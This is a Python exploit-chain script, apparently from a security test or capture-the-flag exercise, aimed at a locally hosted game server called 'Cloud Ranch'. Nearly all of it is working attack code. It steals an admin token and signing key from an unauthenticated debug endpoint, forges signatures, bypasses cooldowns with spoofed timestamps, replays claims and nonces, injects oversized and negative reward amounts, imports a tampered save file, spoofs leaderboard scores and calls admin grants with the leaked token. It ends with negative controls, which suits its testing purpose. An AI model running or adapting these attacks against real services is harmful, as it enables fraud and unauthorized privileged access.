#!/usr/bin/env python3
"""Cloud Ranch end-to-end exploit chain on one fresh guest account.
Shows every vulnerability class in a single run, with state confirmations."""
import urllib.request, urllib.error, http.cookiejar, json, time, re

BASE = "http://127.0.0.1:8791"
LOG = open("evidence/15_exploit_chain.log", "a")

def log(line=""):
    print(line); LOG.write(line + "\n"); LOG.flush()

cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
anon = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

def raw_get(path, opener=None):
    r = (opener or op).open(BASE + path)
    return r.status, dict(r.headers), r.read().decode()

def call(method, path, body=None, label="", headers=None, opener=None, raw=None, quiet=False):
    data = raw if raw is not None else (json.dumps(body).encode() if body is not None else None)
    h = {"Content-Type": "application/json"} if data is not None else {}
    if headers: h.update(headers)
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=h)
    try:
        r = (opener or op).open(req); status, text = r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        status, text = e.code, e.read().decode()
    if not quiet:
        log(f"\n### {label}\n{method} {BASE}{path}")
        if headers: log("HEADERS: " + json.dumps(headers))
        if body is not None: log("PAYLOAD: " + json.dumps(body, ensure_ascii=False))
        if raw is not None: log("RAW: " + raw.decode(errors="replace"))
        log(f"STATUS: {status}\nRESPONSE: {text}")
    return status, text

def state(label):
    st, t = call("GET", "/api/state", None, label)
    return json.loads(t)

def client_sig(obj, key="cr_live_sign_9f2c4b7e1a6d"):
    s = key + "|" + json.dumps(obj, separators=(",", ":"))
    h = 5381
    for ch in s: h = ((h << 5) + h + ord(ch)) & 0xFFFFFFFF
    return format(h, 'x')

log("=" * 78)
log(f"EXPLOIT CHAIN RUN started_at={time.time()}")

# ---- Step 1: secrets from client JS and /debug (no auth) ----
st, hdrs, js = raw_get("/static/app.js", anon)
log("\n### STEP 1a GET /static/app.js (anonymous)")
log(f"STATUS: {st}")
for line in js.splitlines():
    if "SIGN_KEY" in line or "ADMIN_TOKEN" in line or "does not verify" in line:
        log("JS LEAK LINE: " + line.strip())
st, hdrs, dbg = raw_get("/debug", anon)
log("\n### STEP 1b GET /debug (anonymous)")
log(f"STATUS: {st}\nRESPONSE: {dbg}")
d = json.loads(dbg)
ADMIN_TOKEN = d["admin_token"]; SIGN_KEY = d["secret_key"]; FLAG = d["flag"]

# ---- Step 2: fresh guest ----
st, t = call("POST", "/api/login", {"guest": True}, "STEP 2 login guest")
user = json.loads(t)["user"]
log("exploit account = " + user)
state("STEP 2 state (fresh)")

# ---- Step 3: claim amount tamper + bogus signature ----
call("POST", "/api/claim", {"kind": "coins", "amount": 500000, "ts": time.time(), "sig": "definitely-not-a-valid-sig"},
     "STEP 3 /api/claim amount=500000 sig=bogus")
state("STEP 3 state (after amount tamper)")

# ---- Step 4: cooldown bypass with client-controlled ts ----
state("STEP 4 state before (note cooldown_remaining=30)")
t0 = time.time(); last = t0
for i in range(1, 4):
    ts = last + 31
    core = {"kind": "gems", "amount": 100 + i, "ts": ts}
    call("POST", "/api/claim", dict(core, sig=client_sig(core)),
         f"STEP 4.{i} claim gems=+{100+i} ts=prev_ts+31 elapsed_real={time.time()-t0:.3f}s")
    last = ts
state("STEP 4 state after 3 fast claims (cooldown_remaining still >0)")

# ---- Step 5: exact-byte replay of task claim ----
task_raw = json.dumps({"task": "daily_harvest", "ts": 1700000000}).encode()
for i in range(1, 4):
    call("POST", "/api/task/claim", None, f"STEP 5.{i} task claim identical body replay #{i}", raw=task_raw)
state("STEP 5 state after task replay")

# ---- Step 6: batch claim unlimited ----
call("POST", "/api/claim/batch", {"items": [
    {"kind": "coins", "amount": 1000000000},
    {"kind": "gems", "amount": 1000000000},
    {"kind": "coins", "amount": "1234567"},
    {"kind": "diamonds", "amount": 777},
    {"kind": "coins", "amount": -5},
]}, "STEP 6 batch 5 items (huge/string/unknown/negative)")
call("POST", "/api/claim/batch", {"items": [{"kind": "coins", "amount": 1} for _ in range(100)]},
     "STEP 6b batch 100 items")
state("STEP 6 state after batch")

# ---- Step 7: save tamper with stale/original checksum ----
st, t = call("GET", "/api/save", None, "STEP 7a export save")
save = json.loads(t)
orig_checksum = save["checksum"]
tampered = dict(save, coins=888888888, gems=999999, level=12345, inventory=["篡改背包-1", "篡改背包-2"])
call("POST", "/api/save/import", tampered,
     f"STEP 7b import tampered save keeping ORIGINAL checksum {orig_checksum}")
state("STEP 7 state after tampered save import")
st, t = call("GET", "/api/save", None, "STEP 7c export save after tamper")
log("NOTE: fresh checksum after tamper = " + json.loads(t)["checksum"] + " (server recomputes but never validates on import)")

# ---- Step 8: leaderboard spoof ----
call("POST", "/api/leaderboard", {"name": "RedTeamCheater", "score": 999999999999},
     "STEP 8a spoof leaderboard score=999999999999")
call("GET", "/api/leaderboard", None, "STEP 8b leaderboard after spoof")

# ---- Step 9: nonce reuse ----
st, t = call("GET", "/api/nonce", None, "STEP 9a get nonce")
nonce = json.loads(t)["nonce"]
nraw = json.dumps({"task": "daily_harvest", "ts": 1700000333, "nonce": nonce}).encode()
call("POST", "/api/task/claim", None, "STEP 9b task claim with nonce (1st use)", raw=nraw)
call("POST", "/api/task/claim", None, "STEP 9c SAME nonce reused (2nd use)", raw=nraw)

# ---- Step 10: token-only admin grant (NO cookie) ----
call("POST", "/api/admin/grant", {"username": user, "coins": 777777, "gems": 888},
     "STEP 10a admin grant with leaked X-Admin-Token, no cookie at all",
     headers={"X-Admin-Token": ADMIN_TOKEN}, opener=anon)
state("STEP 10b state after token-only admin grant")

# ---- Step 11: negative controls (must fail) ----
call("POST", "/api/admin/grant", {"username": user, "coins": 1, "gems": 1},
     "STEP 11a negative control grant NO token", opener=anon)
call("POST", "/api/admin/grant", {"username": user, "coins": 1, "gems": 1},
     "STEP 11b negative control grant wrong token", headers={"X-Admin-Token": "wrong"}, opener=anon)
call("POST", "/api/leaderboard", {"name": "NoCookie", "score": 1},
     "STEP 11c negative control leaderboard without session", opener=anon)

log("\nCHAIN COMPLETE")
